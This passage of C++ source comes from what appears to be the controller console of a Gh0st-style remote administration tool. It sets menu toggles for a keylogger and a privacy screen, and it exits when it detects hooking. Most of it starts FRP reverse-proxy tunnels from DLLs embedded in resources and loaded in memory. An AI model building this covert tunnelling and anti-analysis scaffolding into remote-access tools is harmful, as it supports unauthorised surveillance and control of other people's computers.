    CMenu* SubMenu = m_MainMenu.GetSubMenu(2);
    if (SubMenu) {
        SubMenu->CheckMenuItem(ID_PARAM_KBLOGGER, m_settings.EnableKBLogger ? MF_CHECKED : MF_UNCHECKED);
        m_needNotify = THIS_CFG.GetInt("settings", "LoginNotify", 0);
        SubMenu->CheckMenuItem(ID_PARAM_LOGIN_NOTIFY, m_needNotify ? MF_CHECKED : MF_UNCHECKED);
        SubMenu->CheckMenuItem(ID_PARAM_ENABLE_LOG, m_settings.EnableLog ? MF_CHECKED : MF_UNCHECKED);
        SubMenu->CheckMenuItem(ID_PARAM_FILE_V2, m_bEnableFileV2 ? MF_CHECKED : MF_UNCHECKED);

        // 互斥逻辑：三种模式 (RunNormal: 0=服务+SYSTEM, 1=普通模式, 2=服务+User)
        if (m_runNormal == 0) {
            // 服务+SYSTEM模式：勾选"守护主控程序"
            SubMenu->CheckMenuItem(ID_RUNAS_SERVICE, MF_CHECKED);
            SubMenu->CheckMenuItem(ID_PARAM_RUN_AS_USER, MF_UNCHECKED);
        }
        else if (m_runNormal == 1) {
            // 普通模式：两个都不勾选
            SubMenu->CheckMenuItem(ID_RUNAS_SERVICE, MF_UNCHECKED);
            SubMenu->CheckMenuItem(ID_PARAM_RUN_AS_USER, MF_UNCHECKED);
        }
        else if (m_runNormal == 2) {
            // 服务+User模式：勾选"降权运行"
            SubMenu->CheckMenuItem(ID_RUNAS_SERVICE, MF_UNCHECKED);
            SubMenu->CheckMenuItem(ID_PARAM_RUN_AS_USER, MF_CHECKED);
        }

        m_bHookWIN = THIS_CFG.GetInt("settings", "HookWIN", 0);
        SubMenu->CheckMenuItem(ID_HOOK_WIN, m_bHookWIN ? MF_CHECKED : MF_UNCHECKED);

        std::string wallpaper = THIS_CFG.GetStr("settings", "Wallpaper", "");
        m_PrivateScreenWallpaper = wallpaper.c_str();
        SubMenu->CheckMenuItem(ID_PARAM_PRIVACY_WALLPAPER, !m_PrivateScreenWallpaper.IsEmpty() ? MF_CHECKED : MF_UNCHECKED);
    }
    // 查找IP定位子菜单并设置勾选状态
    SubMenu = FindSubMenuByCommand(m_MainMenu.GetSubMenu(3), ID_LOCATION_QQWRY);
    if (SubMenu) {
        SubMenu->CheckMenuItem(ID_LOCATION_QQWRY, locType == QQWry ? MF_CHECKED : MF_UNCHECKED);
        SubMenu->CheckMenuItem(ID_LOCATION_IP2REGION, locType == Ip2Region ? MF_CHECKED : MF_UNCHECKED);
    }

    // V2 私钥状态检查
    SubMenu = m_MainMenu.GetSubMenu(1);  // 工具菜单
    if (SubMenu) {
        std::string v2Key = THIS_CFG.GetStr("settings", "V2PrivateKey", "");
        m_v2KeyPath = v2Key;
        bool v2KeyValid = !v2Key.empty() && GetFileAttributesA(v2Key.c_str()) != INVALID_FILE_ATTRIBUTES;
        SubMenu->CheckMenuItem(ID_TOOL_V2_PRIVATEKEY, v2KeyValid ? MF_CHECKED : MF_UNCHECKED);
        SubMenu->EnableMenuItem(ID_TOOL_V2_PRIVATEKEY, GetMasterHash() == GetPwdHash() ? MF_ENABLED : MF_GRAYED);
    }

    std::map<int, std::string> myMap = {{SOFTWARE_CAMERA, std::string(_TR("摄像头"))}, {SOFTWARE_TELEGRAM,  std::string(_TR("电报")) }};
    std::string str = myMap[n];
    LVCOLUMN lvColumn;
    memset(&lvColumn, 0, sizeof(LVCOLUMN));
    lvColumn.mask = LVCF_TEXT;
    lvColumn.pszText = (char*)str.data();
    m_CList_Online.SetColumn(ONLINELIST_VIDEO, &lvColumn);
    timeBeginPeriod(1);
    if (IsFunctionReallyHooked("user32.dll","SetTimer") || IsFunctionReallyHooked("user32.dll", "KillTimer")) {
        THIS_APP->MessageBox(_TR("FUCK!!! 请勿HOOK此程序!"), _TR("提示"), MB_ICONERROR);
        ExitProcess(-1);
        return FALSE;
    }
    int tm = THIS_CFG.GetInt("settings", "Notify", 10);
    tm = min(tm, 10);
#ifdef _DEBUG
    SetTimer(TIMER_CHECK, max(1, tm) * 1000, NULL);
#else
    SetTimer(TIMER_CHECK, max(1, tm) * 60 * 1000, NULL);
#endif
    SetTimer(TIMER_HEARTBEAT_CHECK, 30 * 1000, NULL);
    SetTimer(TIMER_REFRESH_LIST, 1000, NULL);

    // 初始化状态栏统计
    m_ullStartTime = GetTickCount64();
    if (!pwd.empty()) {
        std::string expireDate = ParseExpireDateFromPasscode(pwd);
        m_strExpireDate = expireDate.c_str();
    }
    SetTimer(TIMER_STATUSBAR_UPDATE, 60 * 1000, NULL);  // 每分钟更新
    UpdateStatusBarStats();  // 立即更新一次

    UPDATE_SPLASH(85, "正在启动FRP代理...");
#ifdef _WIN64
    if (InitLocalFrpsServer()) {  // 本地 FRPS 服务器 (仅 64 位，需先于 FRPC 启动)
        Sleep(500);  // 等待 FRPS 启动完成
    }
#endif
    InitFrpClients();
    InitFrpcAuto();  // FRP 自动代理（由上级提供配置）

    UPDATE_SPLASH(90, "正在启动网络服务...");
    // 最后启动SOCKET
    if (!Activate(nPort, m_nMaxConnection, method)) {
        CloseSplash();
        OnCancel();
        return FALSE;
    }

    UPDATE_SPLASH(100, "启动完成!");
    CloseSplash();
    Mprintf("主控程序启动完成: PwdHash= %s HMAC= %s. UpperHash= %s\n", GetPwdHash().c_str(), GetHMAC().c_str(), GetUpperHash().c_str());

    // 延迟初始化状态栏（等待窗口完全显示后再设置分区宽度）
    SetTimer(TIMER_STATUSBAR_INIT, 100, NULL);

    return TRUE;  // 除非将焦点设置到控件，否则返回 TRUE
}

// FRP 线程参数
struct FrpThreadParam {
    CMy2015RemoteDlg* dlg;
    int index;
};

DWORD WINAPI CMy2015RemoteDlg::StartFrpClient(LPVOID param)
{
    FrpThreadParam* p = (FrpThreadParam*)param;
    CMy2015RemoteDlg* This = p->dlg;
    int idx = p->index;
    delete p;

    if (idx < 0 || idx >= (int)This->m_frpInstances.size()) {
        Mprintf("[FRP-%d] Invalid instance index\n", idx);
        return -1;
    }

    auto& inst = This->m_frpInstances[idx];

    // 生成配置文件路径 (index=0 使用 frpc.ini 保持兼容)
    std::string cfgPath = GetFrpSettingsPath();
    if (idx > 0) {
        if (cfgPath.size() > 4 && cfgPath.substr(cfgPath.size() - 4) == ".ini") {
            cfgPath = cfgPath.substr(0, cfgPath.size() - 4);
        }
        cfgPath += "." + std::to_string(idx) + ".ini";
    }

    Mprintf("[FRP-%d] Config: %s, Server: %s\n", idx, cfgPath.c_str(), inst.serverAddr.c_str());

    if (This->m_frpRun == nullptr) {
        Mprintf("[FRP-%d] m_frpRun is null\n", idx);
        return -1;
    }

    Mprintf("[FRP-%d] Calling m_frpRun...\n", idx);
    int n = 0;
    do {
        inst.status = STATUS_RUN;
        n = This->m_frpRun((char*)cfgPath.c_str(), &inst.status);
        if (n) {
            Mprintf("[FRP-%d] Connection failed: %d\n", idx, n);
            WAIT_n(!This->isClosed, 10, 1000);
            if (This->isClosed) break;
        }
    } while (n);

    inst.hThread = NULL;
    Mprintf("[FRP-%d] Thread stopped\n", idx);

    return n;
}

// 检测当前系统是否支持 FRP 功能
// 返回: true=支持, false=不支持
// logPrefix: 日志前缀（如 "[FRP]" 或 "[FRP-Auto]"），为空则不打印日志
static bool IsFrpSupported(const char* logPrefix = nullptr)
{
#ifndef _WIN64
    if (logPrefix) {
        Mprintf("%s 32位版本不支持 FRP 功能\n", logPrefix);
    }
    return false;
#endif

    // 检测 Windows 版本，frpc.dll 使用 Go 1.21+ 编译，需要 Windows 10 或更高版本
    // 使用 RtlGetVersion 获取真实版本号（不受 manifest 影响）
    typedef NTSTATUS(WINAPI* RtlGetVersionPtr)(PRTL_OSVERSIONINFOW);
    RTL_OSVERSIONINFOW osvi = { sizeof(osvi) };
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (hNtdll) {
        RtlGetVersionPtr pRtlGetVersion = (RtlGetVersionPtr)GetProcAddress(hNtdll, "RtlGetVersion");
        if (pRtlGetVersion) pRtlGetVersion(&osvi);
    }

    if (osvi.dwMajorVersion < 10) {
        if (logPrefix) {
            Mprintf("%s 当前系统版本 %d.%d，低于 Windows 10，不支持 FRP 功能\n",
                    logPrefix, osvi.dwMajorVersion, osvi.dwMinorVersion);
        }
        return false;
    }

    return true;
}

void CMy2015RemoteDlg::InitFrpClients()
{
    // 显示初始化消息
#ifdef _WIN64
    int usingFRP = THIS_CFG.GetInt("frp", "UseFrp");
#else
    int usingFRP = 0;
#endif

    // 检查是否有上级配置的 FRP
    std::string frpConfigStr = THIS_CFG.GetStr("settings", "FrpConfig", "");
    std::string frpAutoServer = THIS_CFG.GetStr("frp_auto", "server", "");
    int frpAutoPort = THIS_CFG.GetInt("frp_auto", "remotePort", 0);
    bool hasUpperFrp = !frpConfigStr.empty() || (!frpAutoServer.empty() && frpAutoPort > 0);
    std::string ip = THIS_CFG.GetStr("settings", "master", "");

    CString tip;
    if (hasUpperFrp) {
        // 使用上级配置的 FRP，无需关心公网 IP
        tip = _L("使用上级配置的FRP代理");
    } else {
        std::string firstIP = GetFirstMasterIP(ip);
        tip = !ip.empty() && firstIP != m_IPConverter->getPublicIP() ?
            CString(ip.c_str()) + _L(" 必须是\"公网IP\"或反向代理服务器IP") :
            _L("请设置\"公网IP\"，或使用反向代理服务器的IP");
        tip += usingFRP ? _TR("[使用FRP]") : _TR("[未使用FRP]");
    }
    CharMsg* msg = new CharMsg(tip);
    PostMessageA(WM_SHOWMESSAGE, (WPARAM)msg, NULL);

    auto langDir = THIS_CFG.GetStr("settings", "LangDir", "./lang");
    langDir = langDir.empty() ? "./lang" : langDir;
    if (!PathFileExists(langDir.c_str())) {
        CharMsg* msg = new CharMsg(_TR("请通过\"扩展\"菜单指定语言包目录以支持多语言"));
        PostMessageA(WM_SHOWMESSAGE, (WPARAM)msg, NULL);
    }
    if (!m_HasLocDB) {
        CharMsg* msg = new CharMsg(_TR("请将IP数据库文件放于当前程序目录"));
        PostMessageA(WM_SHOWMESSAGE, (WPARAM)msg, NULL);
    }

    if (!m_superPass.empty() && GetUpperHash() == GetPwdHash()) {
        // 检查 V2 私钥配置
        std::string v2KeyPath = m_v2KeyPath;
        if (v2KeyPath.empty()) {
            CharMsg* msg = new CharMsg(_TR("V2私钥未配置，请通过\"工具→V2私钥设置\"菜单选择私钥文件"));
            PostMessageA(WM_SHOWMESSAGE, (WPARAM)msg, NULL);
        }
        else if (GetFileAttributesA(v2KeyPath.c_str()) == INVALID_FILE_ATTRIBUTES) {
            std::string tip = std::string(_TR("V2私钥文件不存在: ")) + v2KeyPath;
            CharMsg* msg = new CharMsg(tip.c_str());
            PostMessageA(WM_SHOWMESSAGE, (WPARAM)msg, NULL);
        }
    }

    usingFRP = ip.empty() ? 0 : usingFRP;
    if (!usingFRP) return;

    // 检测系统是否支持 FRP（64位 + Windows 10+）
    if (!IsFrpSupported("[FRP]")) {
        CharMsg* msg = new CharMsg(_TR("FRP 功能需要 64 位 Windows 10 或更高版本"));
        PostMessageA(WM_SHOWMESSAGE, (WPARAM)msg, NULL);
        return;
    }

    // 加载 FRP DLL（只加载一次）
    DWORD size = 0;
    LPBYTE frpcData = ReadResource(IDR_BINARY_FRPC, size);
    if (frpcData == nullptr) {
        Mprintf("[FRP] Failed to read FRP DLL\n");
        return;
    }
    m_hFrpDll = MemoryLoadLibrary(frpcData, size);
    SAFE_DELETE_ARRAY(frpcData);
    if (m_hFrpDll == NULL) {
        Mprintf("[FRP] Failed to load FRP DLL\n");
        return;
    }
    m_frpRun = (FrpRunFunc)MemoryGetProcAddress(m_hFrpDll, "Run");
    if (!m_frpRun) {
        Mprintf("[FRP] Failed to get FRP function\n");
        return;
    }

    // 解析多个服务端地址
    auto servers = StringToVector(ip, ';');
    Mprintf("[FRP] Starting %d connections\n", (int)servers.size());

    // 先添加所有实例（避免 vector 重新分配导致的竞争问题）
    m_frpInstances.reserve(servers.size());
    for (size_t i = 0; i < servers.size(); ++i) {
        FrpInstance inst;
        inst.serverAddr = servers[i];
        inst.status = STATUS_RUN;
        m_frpInstances.push_back(inst);
    }

    // 再创建所有线程
    for (size_t i = 0; i < m_frpInstances.size(); ++i) {
        FrpThreadParam* param = new FrpThreadParam{ this, (int)i };
        m_frpInstances[i].hThread = CreateThread(NULL, 0, StartFrpClient, param, 0, NULL);
    }
}

void CMy2015RemoteDlg::StopAllFrpClients()
{
    if (m_frpInstances.empty()) {
        Mprintf("[FRP] No instances to stop\n");
        return;
    }

    // 通知所有实例退出
    for (size_t i = 0; i < m_frpInstances.size(); ++i) {
        m_frpInstances[i].status = STATUS_EXIT;
    }

    // 等待所有线程结束
    for (size_t i = 0; i < m_frpInstances.size(); ++i) {
        while (m_frpInstances[i].hThread) {
            Sleep(20);
        }
    }

    m_frpInstances.clear();
    Mprintf("[FRP] All connections stopped\n");
    // 注意：不释放 m_hFrpDll，会导致崩溃
}

//////////////////////////////////////////////////////////////////////////
// 本地 FRPS 服务器 (仅 64 位支持)
//////////////////////////////////////////////////////////////////////////

#ifdef _WIN64
bool CMy2015RemoteDlg::InitLocalFrpsServer()
{
    // 检查是否启用本地 FRPS
    FrpsConfig config = CFrpsForSubDlg::GetFrpsConfig();
    if (!config.enabled || !config.localFrps) {
        Mprintf("[FRPS] Local FRPS not enabled\n");
        return false;
    }

    // 检测系统是否支持 FRPS（64位 + Windows 10+）
    if (!IsFrpSupported("[FRPS]")) {
        CharMsg* msg = new CharMsg(_TR("FRP 功能需要 64 位 Windows 10 或更高版本"));
        PostMessageA(WM_SHOWMESSAGE, (WPARAM)msg, NULL);
        return false;
    }

    if (config.token.empty() || config.port <= 0) {
        Mprintf("[FRPS] Invalid config: token empty or port invalid\n");
        return false;
    }

    // 加载 FRPS DLL
    DWORD size = 0;
    LPBYTE frpsData = ReadResource(IDR_BINARY_FRPS, size);
    if (frpsData == nullptr) {
        Mprintf("[FRPS] Failed to read FRPS DLL from resource\n");
        return false;
    }

    m_hFrpsDll = MemoryLoadLibrary(frpsData, size);
    SAFE_DELETE_ARRAY(frpsData);
    if (m_hFrpsDll == NULL) {
        Mprintf("[FRPS] Failed to load FRPS DLL\n");
        return false;
    }

    m_frpsRunSimpleWithToken = (FrpsRunSimpleWithTokenFunc)MemoryGetProcAddress(m_hFrpsDll, "RunSimpleWithToken");
    if (!m_frpsRunSimpleWithToken) {
        Mprintf("[FRPS] Failed to get RunSimpleWithToken function\n");
        // 注意：不释放 Go DLL，运行时已启动，释放会崩溃
        return false;
    }

    // 启动 FRPS 服务器线程
    m_frpsStatus = STATUS_RUN;
    m_hFrpsThread = CreateThread(NULL, 0, StartLocalFrpsServer, this, 0, NULL);
    if (m_hFrpsThread == NULL) {
        Mprintf("[FRPS] Failed to create FRPS thread\n");
        m_frpsStatus = STATUS_UNKNOWN;
        // 注意：不释放 Go DLL，会导致崩溃
        return false;
    }

    Mprintf("[FRPS] Local FRPS server starting on port %d\n", config.port);

    return true;
}

DWORD WINAPI CMy2015RemoteDlg::StartLocalFrpsServer(LPVOID param)
{
    CMy2015RemoteDlg* pThis = (CMy2015RemoteDlg*)param;
    if (!pThis || !pThis->m_frpsRunSimpleWithToken) return 1;

    FrpsConfig config = CFrpsForSubDlg::GetFrpsConfig();

    // 调用 RunSimpleWithToken(token, bindPort, logFile, logLevel, logMaxDays, statusPtr)
    // 传 NULL 表示使用默认值 (./frps.log, info, 60)
    int result = pThis->m_frpsRunSimpleWithToken(
        (char*)config.token.c_str(),
        config.port,
        NULL,  // logFile: 使用默认值 ./frps.log
        NULL,  // logLevel: 使用默认值 info
        0,     // logMaxDays: 使用默认值 60
        &pThis->m_frpsStatus
    );

    Mprintf("[FRPS] Server stopped with result: %d\n", result);
    pThis->m_hFrpsThread = NULL;
    return result;
}

void CMy2015RemoteDlg::StopLocalFrpsServer()
{
    if (m_hFrpsThread == NULL) {
        return;
    }

    Mprintf("[FRPS] Stopping local FRPS server...\n");
    m_frpsStatus = STATUS_EXIT;

    // 等待线程结束（轮询方式，与 FRPC 保持一致）
    while (m_hFrpsThread) {
        Sleep(20);
    }

    // 注意：不释放 m_hFrpsDll，会导致崩溃
    Mprintf("[FRPS] Local FRPS server stopped\n");
}
#endif

//////////////////////////////////////////////////////////////////////////
// FRP 自动代理（由上级提供配置）
//////////////////////////////////////////////////////////////////////////

// 解析 FRP 自动代理配置
// 输入格式: serverAddr:serverPort-remotePort-expireDate-privilegeKey
// 示例: frp.example.com:7000-20080-20260323-a1b2c3d4... (自定义FRP: 32字符 privilegeKey)
// 示例: frp.example.com:7000-20080-20260323-ENC:xxx     (官方FRP: 编码的 token)
CMy2015RemoteDlg::FrpAutoConfig CMy2015RemoteDlg::ParseFrpAutoConfig(const std::string& config, bool heartbeat)
{
    FrpAutoConfig cfg;
    if (config.empty()) return cfg;

    // 格式: serverAddr:serverPort-remotePort-expireDate-authValue
    // authValue 可以是:
    //   - 32字符十六进制: 自定义 FRP 模式 (privilegeKey = MD5(token + timestamp))
    //   - ENC:xxx: 官方 FRP 模式 (编码的 token)
    // 注意：域名可能包含 '-'，所以需要从后往前解析

    // 从最后一个 '-' 提取 authValue
    size_t lastDash = config.rfind('-');
    if (lastDash == std::string::npos || lastDash == 0) {
        Mprintf("[FRP-Auto] 配置格式错误（缺少authValue分隔符）: %s\n", config.c_str());
        return cfg;
    }
    cfg.privilegeKey = config.substr(lastDash + 1);

    // 检测是否为编码的 token (官方 FRP 模式)
    cfg.isEncodedToken = (cfg.privilegeKey.length() >= 4 && cfg.privilegeKey.substr(0, 4) == "ENC:");

    // 验证 authValue 格式
    if (!cfg.isEncodedToken && cfg.privilegeKey.length() != 32) {
        Mprintf("[FRP-Auto] privilegeKey 长度错误 (期望32, 实际%d): %s\n",
                (int)cfg.privilegeKey.length(), cfg.privilegeKey.c_str());
        return cfg;
    }

    // 继续解析剩余部分: serverAddr:serverPort-remotePort-expireDate
    std::string remaining = config.substr(0, lastDash);

    // 从剩余部分提取 expireDate（最后8字符）
    size_t expireDash = remaining.rfind('-');
    if (expireDash == std::string::npos || expireDash == 0) {
        Mprintf("[FRP-Auto] 配置格式错误（缺少expireDate分隔符）: %s\n", config.c_str());
        return cfg;
    }
    cfg.expireDate = remaining.substr(expireDash + 1);
    if (cfg.expireDate.length() != 8) {
        Mprintf("[FRP-Auto] expireDate 格式错误: %s\n", cfg.expireDate.c_str());
        return cfg;
    }

    // 继续解析: serverAddr:serverPort-remotePort
    remaining = remaining.substr(0, expireDash);

    // 提取 remotePort
    size_t portDash = remaining.rfind('-');
    if (portDash == std::string::npos || portDash == 0) {
        Mprintf("[FRP-Auto] 配置格式错误（缺少remotePort分隔符）: %s\n", config.c_str());
        return cfg;
    }
    std::string remotePortStr = remaining.substr(portDash + 1);

    // 提取 serverAddr:serverPort
    std::string addrPort = remaining.substr(0, portDash);

    // 解析 serverAddr:serverPort（使用 rfind 支持域名和 IPv6）
    size_t colonPos = addrPort.rfind(':');
    if (colonPos == std::string::npos) {
        Mprintf("[FRP-Auto] 地址格式错误: %s\n", addrPort.c_str());
        return cfg;
    }

    cfg.serverAddr = addrPort.substr(0, colonPos);
    try {
        cfg.serverPort = std::stoi(addrPort.substr(colonPos + 1));
        cfg.remotePort = std::stoi(remotePortStr);
    } catch (...) {
        Mprintf("[FRP-Auto] 端口解析错误\n");
        return cfg;
    }

    cfg.enabled = !cfg.serverAddr.empty() &&
                  cfg.remotePort > 0 &&
                  !cfg.privilegeKey.empty();

    if (!cfg.enabled) {
        Mprintf("[FRP-Auto] 配置无效: server=%s, remotePort=%d\n",
                cfg.serverAddr.c_str(), cfg.remotePort);
    } else {
        if(!heartbeat) 
            Mprintf("[FRP-Auto] 配置解析成功: server=%s:%d, remotePort=%d, mode=%s\n",
                cfg.serverAddr.c_str(), cfg.serverPort, cfg.remotePort,
                cfg.isEncodedToken ? "官方FRP(token)" : "自定义FRP(privilegeKey)");
    }

    return cfg;
}

// 获取有效的主控地址（优先使用上级FRP配置）
// 返回值：是否使用了FRP地址
bool CMy2015RemoteDlg::GetEffectiveMasterAddress(std::string& outIP, int& outPort, bool heartbeat)
{
    // 默认使用本地配置
    outIP = THIS_CFG.GetStr("settings", "master", "");
    outPort = THIS_CFG.Get1Int("settings", "ghost", ';', 6543);
    if (outPort <= 0) outPort = 6543;

    // 检查是否有上级 FRP 配置
    std::string frpConfigStr = THIS_CFG.GetStr("settings", "FrpConfig", "");
    if (!frpConfigStr.empty()) {
        FrpAutoConfig frpCfg = ParseFrpAutoConfig(frpConfigStr, heartbeat);
        if (frpCfg.enabled && frpCfg.remotePort > 0) {
            outIP = frpCfg.serverAddr;
            outPort = frpCfg.remotePort;
            return true;  // 使用了 FRP 地址
        }
    }
    return false;  // 使用本地配置
}

// 日期字符串转 Unix 时间戳（当天 23:59:59）
// 输入: "20260323" -> 输出: 1774329599 (2026-03-23 23:59:59 UTC)
static time_t DateToTimestamp(const std::string& dateStr)
{
    if (dateStr.length() != 8) return 0;
    try {
        struct tm t = {0};
        t.tm_year = std::stoi(dateStr.substr(0, 4)) - 1900;
        t.tm_mon = std::stoi(dateStr.substr(4, 2)) - 1;
        t.tm_mday = std::stoi(dateStr.substr(6, 2));
        t.tm_hour = 23; t.tm_min = 59; t.tm_sec = 59;
        return mktime(&t);
    } catch (...) {
        return 0;
    }
}

// FRP 自动代理线程函数
// 自定义 FRP: 使用 RunSimpleTcp (privilegeKey + timestamp)
typedef int (*FrpRunSimpleTcpFunc)(
    const char* privilegeKey,
    long timestamp,
    const char* serverAddr,
    int serverPort,
    int localPort,
    int remotePort,
    int* statusPtr
);

// 官方 FRP: 使用 RunSimpleTcpWithToken (token only)
typedef int (*FrpRunSimpleTcpWithTokenFunc)(
    const char* token,
    const char* serverAddr,
    int serverPort,
    int localPort,
    int remotePort,
    int* statusPtr
);

static DWORD WINAPI FrpcAutoThreadProc(LPVOID param)
{
    CMy2015RemoteDlg* pDlg = (CMy2015RemoteDlg*)param;
    auto& cfg = pDlg->m_frpAutoConfig;

    // 获取本地监听端口（ghost 可能是分号分割的多端口，取第一个）
    int localPort = THIS_CFG.Get1Int("settings", "ghost", ';', 6543);

    Mprintf("[FRP-Auto] 线程启动: %s:%d -> localhost:%d -> frps:%d (有效期至 %s, 模式: %s)\n",
            cfg.serverAddr.c_str(), cfg.serverPort, localPort, cfg.remotePort,
            cfg.expireDate.c_str(), cfg.isEncodedToken ? "官方FRP" : "自定义FRP");

    pDlg->m_frpAutoStatus = CMy2015RemoteDlg::STATUS_RUN;
    int result = 1;

    if (cfg.isEncodedToken) {
        // 官方 FRP 模式: 解码 token 并使用 RunSimpleTcpWithToken
        std::string token = DecodeFrpToken(cfg.privilegeKey);
        if (token.empty()) {
            Mprintf("[FRP-Auto] Token 解码失败\n");
            pDlg->m_frpAutoStatus = CMy2015RemoteDlg::STATUS_STOP;
            pDlg->m_hFrpAutoThread = NULL;
            return 1;
        }

        FrpRunSimpleTcpWithTokenFunc RunSimpleTcpWithToken = pDlg->m_hFrpDll ?
            (FrpRunSimpleTcpWithTokenFunc)MemoryGetProcAddress(pDlg->m_hFrpDll, "RunSimpleTcpWithToken") : nullptr;

        if (!RunSimpleTcpWithToken) {
            Mprintf("[FRP-Auto] 获取 RunSimpleTcpWithToken 函数失败\n");
            pDlg->m_frpAutoStatus = CMy2015RemoteDlg::STATUS_STOP;
            pDlg->m_hFrpAutoThread = NULL;
            return 1;
        }

        result = RunSimpleTcpWithToken(
            token.c_str(),
            cfg.serverAddr.c_str(),
            cfg.serverPort,
            localPort,
            cfg.remotePort,
            &pDlg->m_frpAutoStatus
        );
    } else {
        // 自定义 FRP 模式: 使用 RunSimpleTcp (privilegeKey + timestamp)
        time_t timestamp = DateToTimestamp(cfg.expireDate);

        Mprintf("[FRP-Auto] 自定义模式参数: privilegeKey=%s, timestamp=%lld, expireDate=%s\n",
                cfg.privilegeKey.c_str(), (long long)timestamp, cfg.expireDate.c_str());

        FrpRunSimpleTcpFunc RunSimpleTcp = pDlg->m_hFrpDll ?
            (FrpRunSimpleTcpFunc)MemoryGetProcAddress(pDlg->m_hFrpDll, "RunSimpleTcp") : nullptr;

        if (!RunSimpleTcp) {
            Mprintf("[FRP-Auto] 获取 RunSimpleTcp 函数失败\n");
            pDlg->m_frpAutoStatus = CMy2015RemoteDlg::STATUS_STOP;
            pDlg->m_hFrpAutoThread = NULL;
            return 1;
        }

        result = RunSimpleTcp(
            cfg.privilegeKey.c_str(),
            (long)timestamp,
            cfg.serverAddr.c_str(),
            cfg.serverPort,
            localPort,
            cfg.remotePort,
            &pDlg->m_frpAutoStatus
        );
    }

    if (result != 0) {
        Mprintf("[FRP-Auto] 连接失败，错误码: %d\n", result);
    }

    pDlg->m_frpAutoStatus = CMy2015RemoteDlg::STATUS_STOP;
    pDlg->m_hFrpAutoThread = NULL;
    return result;
}

// 启动 FRP 自动代理
void CMy2015RemoteDlg::StartFrpcAuto(const FrpAutoConfig& cfg)
{
    if (!cfg.enabled) {
        Mprintf("[FRP-Auto] 配置无效，不启动\n");
        return;
    }

    // 检测系统是否支持 FRP（64位 + Windows 10+）
    if (!IsFrpSupported("[FRP-Auto]")) {
        return;
    }

    // 加载 FRP DLL（复用现有的 m_hFrpDll，如果还没加载则加载）
    if (!m_hFrpDll) {
        DWORD size = 0;
        LPBYTE frpcData = ReadResource(IDR_BINARY_FRPC, size);
        if (frpcData == nullptr) {
            Mprintf("[FRP-Auto] 读取 FRP DLL 资源失败\n");
            return;
        }
        m_hFrpDll = MemoryLoadLibrary(frpcData, size);
        SAFE_DELETE_ARRAY(frpcData);
        if (m_hFrpDll == NULL) {
            Mprintf("[FRP-Auto] 加载 FRP DLL 失败\n");
            return;
        }
    }

    // 保存配置
    m_frpAutoConfig = cfg;

    // 保存到配置文件（用于下次启动自动恢复）
    THIS_CFG.SetStr("frp_auto", "server", cfg.serverAddr);
    THIS_CFG.SetInt("frp_auto", "serverPort", cfg.serverPort);
    THIS_CFG.SetInt("frp_auto", "remotePort", cfg.remotePort);
    THIS_CFG.SetStr("frp_auto", "privilegeKey", cfg.privilegeKey);
    THIS_CFG.SetStr("frp_auto", "expireDate", cfg.expireDate);

    // 启动线程
    m_frpAutoStatus = STATUS_UNKNOWN;
    m_hFrpAutoThread = CreateThread(NULL, 0, FrpcAutoThreadProc, this, 0, NULL);

    // 设置状态栏显示的 FRP 地址 (IP:Port)
    m_strFrpAddr.Format(_T("%hs:%d"), cfg.serverAddr.c_str(), cfg.remotePort);
    // 直接更新状态栏 FRP 分区（不触发 OnSize 避免循环）
    if (m_StatusBar.GetSafeHwnd()) {
        m_StatusBar.SetPaneInfo(1, m_StatusBar.GetItemID(1), SBPS_NORMAL, 250);
        m_StatusBar.SetPaneText(1, m_strFrpAddr);
    }

    Mprintf("[FRP-Auto] 启动自动代理: %s:%d -> frps:%d\n",
            cfg.serverAddr.c_str(), cfg.serverPort, cfg.remotePort);
}

// 停止 FRP 自动代理
void CMy2015RemoteDlg::StopFrpcAuto()
{
    if (m_hFrpAutoThread == NULL) return;

    Mprintf("[FRP-Auto] 正在停止...\n");
    m_frpAutoStatus = STATUS_EXIT;

    // 等待线程结束（最多等待 5 秒）
    DWORD waitResult = WaitForSingleObject(m_hFrpAutoThread, 5000);
    if (waitResult == WAIT_TIMEOUT) {
        Mprintf("[FRP-Auto] 等待超时，强制终止\n");
        TerminateThread(m_hFrpAutoThread, 0);
    }

    m_hFrpAutoThread = NULL;
    m_frpAutoStatus = STATUS_STOP;

    // 清除状态栏 FRP 地址
    m_strFrpAddr.Empty();
    // 直接更新状态栏 FRP 分区（不触发 OnSize 避免循环）
    if (m_StatusBar.GetSafeHwnd()) {
        m_StatusBar.SetPaneInfo(1, m_StatusBar.GetItemID(1), SBPS_NORMAL, 0);
        m_StatusBar.SetPaneText(1, _T(""));
    }

    Mprintf("[FRP-Auto] 已停止\n");
}

// 启动时自动恢复 FRP 自动代理
void CMy2015RemoteDlg::InitFrpcAuto()
{
    // 从配置文件读取 FRP 自动代理配置
    std::string frpConfigStr = THIS_CFG.GetStr("settings", "FrpConfig", "");

    // 如果 [settings] FrpConfig 不为空，解析并更新 [frp_auto] 节
    if (!frpConfigStr.empty()) {
        FrpAutoConfig cfg = ParseFrpAutoConfig(frpConfigStr);
        if (cfg.enabled) {
            Mprintf("[FRP-Auto] 从 FrpConfig 解析配置: %s:%d -> %d\n",
                    cfg.serverAddr.c_str(), cfg.serverPort, cfg.remotePort);
            StartFrpcAuto(cfg);
            return;
        }
    }

    // 如果没有 FrpConfig，尝试从 [frp_auto] 节读取（兼容旧配置）
    std::string server = THIS_CFG.GetStr("frp_auto", "server", "");
    if (server.empty()) return;

    FrpAutoConfig cfg;
    cfg.enabled = true;
    cfg.serverAddr = server;
    cfg.serverPort = THIS_CFG.GetInt("frp_auto", "serverPort", 7000);
    cfg.remotePort = THIS_CFG.GetInt("frp_auto", "remotePort", 0);
    cfg.privilegeKey = THIS_CFG.GetStr("frp_auto", "privilegeKey", "");
    cfg.expireDate = THIS_CFG.GetStr("frp_auto", "expireDate", "");

    if (cfg.remotePort > 0 && !cfg.privilegeKey.empty()) {
        Mprintf("[FRP-Auto] 从配置文件恢复: %s:%d -> %d\n",
                cfg.serverAddr.c_str(), cfg.serverPort, cfg.remotePort);
        StartFrpcAuto(cfg);
    }
}

//////////////////////////////////////////////////////////////////////////

void CMy2015RemoteDlg::ApplyFrpSettings()
{
    auto master = THIS_CFG.GetStr("settings", "master");
    if (master.empty()) return;

    auto servers = StringToVector(master, ';');
    std::string basePath = GetFrpSettingsPath();  // frpc.ini
    std::string baseNoExt = basePath;

    // 移除 .ini 扩展名，用于生成 frpc.1.ini, frpc.2.ini ...
    if (baseNoExt.size() > 4 && baseNoExt.substr(baseNoExt.size() - 4) == ".ini") {
